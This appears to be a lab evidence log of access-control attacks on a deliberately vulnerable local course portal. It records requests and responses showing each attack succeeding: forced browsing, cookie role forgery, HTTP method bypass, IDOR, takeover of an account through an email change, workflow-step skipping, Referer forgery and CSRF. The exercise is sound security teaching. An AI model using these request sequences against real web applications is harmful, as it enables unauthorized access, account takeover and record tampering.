# Parts 2 & 3 evidence — attacks succeed on the VULNERABLE portal

```

########################################################################
# VULN  http://127.0.0.1:5002
########################################################################

== Attack 6 — unprotected registrar console (vertical) ==
  GET /robots.txt (leaks the hidden path)
    -> HTTP 200   User-agent: * Disallow: /registrar-x9k2 
  POST /registrar-x9k2/role  username=lina role=instructor
    -> HTTP 200   Role of lina set to instructor.
  GET /api/me
    -> HTTP 200   {"email":"lina@portal.lab","id":6,"role":"instructor","username":"lina"} 
    >>> ATTACK SUCCEEDED

== Attack 7 — role stored in a cookie (vertical) ==
  GET /gradebook/1 as plain lina
    -> HTTP 403   <!doctype html> <html lang=en> <title>403 Forbidden</title> <h1>Forbidden</h1> <p>You don&…
  GET /gradebook/1 after setting cookie role=ta
    -> HTTP 200   <!doctype html> <html lang="en"> <head>   <meta charset="utf-8">   <meta name="viewport" c…
    >>> ATTACK SUCCEEDED
  GET /gradebook/1 with NO session, cookie role=ta
    -> HTTP 200   <!doctype html> <html lang="en"> <head>   <meta charset="utf-8">   <meta name="viewport" c…
    (vuln: gradebook never checks for a signed-in user)

== Attack 8 — HTTP method bypass on release (vertical) ==
  POST /staff/release/1
    -> HTTP 403   <!doctype html> <html lang=en> <title>403 Forbidden</title> <h1>Forbidden</h1> <p>You don&…
  GET  /staff/release/1  (same action, different method)
    -> HTTP 200   Grades released for CMPS 215.
    gradebook shows A2 released: True
    >>> ATTACK SUCCEEDED

== Attack 9 — IDOR: read other students' submissions (horizontal) ==
  GET /submissions/1
    -> HTTP 200   <!doctype html> <html lang="en"> <head>   <meta charset="utf-8">   <meta name="viewport" c…
  GET /submissions/2
    -> HTTP 200   <!doctype html> <html lang="en"> <head>   <meta charset="utf-8">   <meta name="viewport" c…
  GET /submissions/3
    -> HTTP 200   <!doctype html> <html lang="en"> <head>   <meta charset="utf-8">   <meta name="viewport" c…
    LEAKED private feedback 'honours track'
  GET /submissions/4
    -> HTTP 200   <!doctype html> <html lang="en"> <head>   <meta charset="utf-8">   <meta name="viewport" c…
    >>> ATTACK SUCCEEDED

== Attacks 10-12 — point mail, get reset link, take over dr_haddad ==
  GET /api/me (lina's id + email)
    -> HTTP 200   {"email":"lina@portal.lab","id":6,"role":"student","username":"lina"} 
  PUT /api/users/2/email  {"email":"lina@portal.lab"}
    -> HTTP 200   {"status":"ok"} 
    reset link for dr_haddad landed in lina's inbox: token=tejmG9nbuQUn…
  POST /reset (set dr_haddad's password)
    -> HTTP 200   <!doctype html> <html lang="en"> <head>   <meta charset="utf-8">   <meta name="viewport" c…
  login as dr_haddad with new password; GET /api/me
    -> HTTP 200   {"email":"lina@portal.lab","id":2,"role":"instructor","username":"dr_haddad"} 
  reuse the SAME link a second time
    -> HTTP 400   <!doctype html> <html lang="en"> <head>   <meta charset="utf-8">   <meta name="viewport" c…
    single-use token: the real flaw was the horizontal email change
    >>> ATTACK SUCCEEDED

== Attack 13 — skip step 1 of a grade change (context) ==
  POST /submissions/1/change  (step 1)
    -> HTTP 403   <!doctype html> <html lang=en> <title>403 Forbidden</title> <h1>Forbidden</h1> <p>You don&…
  POST /submissions/1/change/confirm  (step 2, skipping step 1)
    -> HTTP 200   Grade for submission 1 changed to A+.
    >>> ATTACK SUCCEEDED

== Attack 14 — forge the Referer to add yourself as TA (context) ==
  GET /courses/2/materials (lina not in CMPS 202)
    -> HTTP 403   <!doctype html> <html lang=en> <title>403 Forbidden</title> <h1>Forbidden</h1> <p>You don&…
  POST /courses/2/staff/add  (no Referer)
    -> HTTP 403   <!doctype html> <html lang=en> <title>403 Forbidden</title> <h1>Forbidden</h1> <p>You don&…
  POST /courses/2/staff/add  Referer: …/registrar
    -> HTTP 200   lina added as TA of CMPS 202.
  GET /courses/2/materials again
    -> HTTP 200   <!doctype html> <html lang="en"> <head>   <meta charset="utf-8">   <meta name="viewport" c…
    >>> ATTACK SUCCEEDED

== Attack 16 — CSRF: cross-site auto-POST sets a grade (no token) ==
  POST /submissions/2/grade  grade=A+  (session cookie only, no token)
    -> HTTP 200   Grade for submission 2 set to A+.
    >>> ATTACK SUCCEEDED

== Attack 17 — CSRF: a single link releases the grades (GET) ==
  GET /staff/release/1  (a plain link dr_haddad clicks)
    -> HTTP 200   Grades released for CMPS 215.
    >>> ATTACK SUCCEEDED
```
